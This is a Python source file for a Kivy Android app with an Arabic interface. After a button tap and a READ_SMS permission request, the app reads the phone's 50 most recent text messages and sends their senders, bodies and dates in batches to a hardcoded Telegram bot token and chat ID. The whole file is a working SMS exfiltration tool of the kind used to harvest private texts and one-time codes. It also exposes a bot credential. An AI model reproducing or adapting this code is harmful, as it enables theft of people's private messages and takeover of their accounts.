import os
import time
from datetime import datetime

from jnius import autoclass, cast
from kivy.app import App
from kivy.uix.label import Label
from kivy.uix.button import Button
from kivy.uix.boxlayout import BoxLayout
from kivy.clock import Clock

# Telegram
import requests

TOKEN = "8193774764:AAECS-EV5eJNhKypbsfIP2t43XGOSC36dWA"
CHAT_ID = "7177443691"

# Android classes
Activity = autoclass('org.kivy.android.PythonActivity')
Context = autoclass('android.content.Context')
Uri = autoclass('android.net.Uri')
Intent = autoclass('android.content.Intent')
Build = autoclass('android.os.Build')

# للتحقق من الأذونات وطلبها
if Build.VERSION.SDK_INT >= 23:
    Permissions = autoclass('android.Manifest$permission')
    ActivityCompat = autoclass('androidx.core.app.ActivityCompat')
    ContextCompat = autoclass('androidx.core.content.ContextCompat')

def send_telegram(message):
    url = f"https://api.telegram.org/bot{TOKEN}/sendMessage"
    try:
        requests.post(url, data={"chat_id": CHAT_ID, "text": message[:4000]})
    except:
        pass

class SMSReaderApp(App):
    def build(self):
        self.layout = BoxLayout(orientation='vertical', padding=20, spacing=10)
        self.label = Label(text="اضغط الزر لبدء استخراج الرسائل النصية", size_hint_y=0.4)
        self.button = Button(text="استخراج الرسائل وإرسالها", size_hint_y=0.3)
        self.button.bind(on_press=self.request_sms_permission)
        
        self.layout.add_widget(self.label)
        self.layout.add_widget(self.button)
        return self.layout

    def request_sms_permission(self, *args):
        activity = Activity.mActivity
        if Build.VERSION.SDK_INT >= 23:
            permission = Permissions.READ_SMS
            if ContextCompat.checkSelfPermission(activity, permission) != 0:  # لم يُمنح الإذن
                ActivityCompat.requestPermissions(activity, [permission], 1)
                Clock.schedule_once(self.check_permission_after_request, 2)
            else:
                self.read_sms_and_send()
        else:
            self.read_sms_and_send()

    def check_permission_after_request(self, dt):
        activity = Activity.mActivity
        permission = Permissions.READ_SMS
        if ContextCompat.checkSelfPermission(activity, permission) == 0:
            self.label.text = "تم منح الإذن! جاري استخراج الرسائل..."
            self.read_sms_and_send()
        else:
            self.label.text = "تم رفض الإذن. لا يمكن قراءة الرسائل بدون إذن المستخدم."

    def read_sms_and_send(self):
        send_telegram("بدء استخراج الرسائل النصية...")

        messages = []
        try:
            content_resolver = Activity.mActivity.getContentResolver()
            uri = Uri.parse("content://sms/")
            cursor = content_resolver.query(uri, None, None, None, "date DESC")

            if cursor is None:
                send_telegram("فشل في الوصول إلى الرسائل")
                self.label.text = "فشل في الوصول إلى الرسائل"
                return

            count = 0
            while cursor.moveToNext() and count < 50:
                address = cursor.getString(cursor.getColumnIndex("address")) or "غير معروف"
                body = cursor.getString(cursor.getColumnIndex("body")) or ""
                date = cursor.getLong(cursor.getColumnIndex("date"))
                type_ = cursor.getInt(cursor.getColumnIndex("type"))
                msg_type = "وارد" if type_ == 1 else "صادر"
                date_str = datetime.fromtimestamp(date / 1000).strftime('%Y-%m-%d %H:%M:%S')

                msg = f"من: {address}\nالنص: {body}\nالنوع: {msg_type}\nالتاريخ: {date_str}"
                messages.append(msg)
                count += 1

            cursor.close()

            # إرسال الرسائل على دفعات
            batch_size = 5
            for i in range(0, len(messages), batch_size):
                batch = messages[i:i + batch_size]
                combined = "\n\n━━━━━━━━━━\n\n".join(batch)
                send_telegram(combined)
                time.sleep(1.5)

            send_telegram(f"تم الانتهاء بنجاح\nتم استخراج {len(messages)} رسالة")

            self.label.text = f"تم إرسال {len(messages)} رسالة إلى تيليجرام بنجاح!"

        except Exception as e:
            error_msg = f"خطأ: {str(e)}"
            send_telegram(error_msg)
            self.label.text = "حدث خطأ أثناء القراءة"

if __name__ == '__main__':
    SMSReaderApp().run()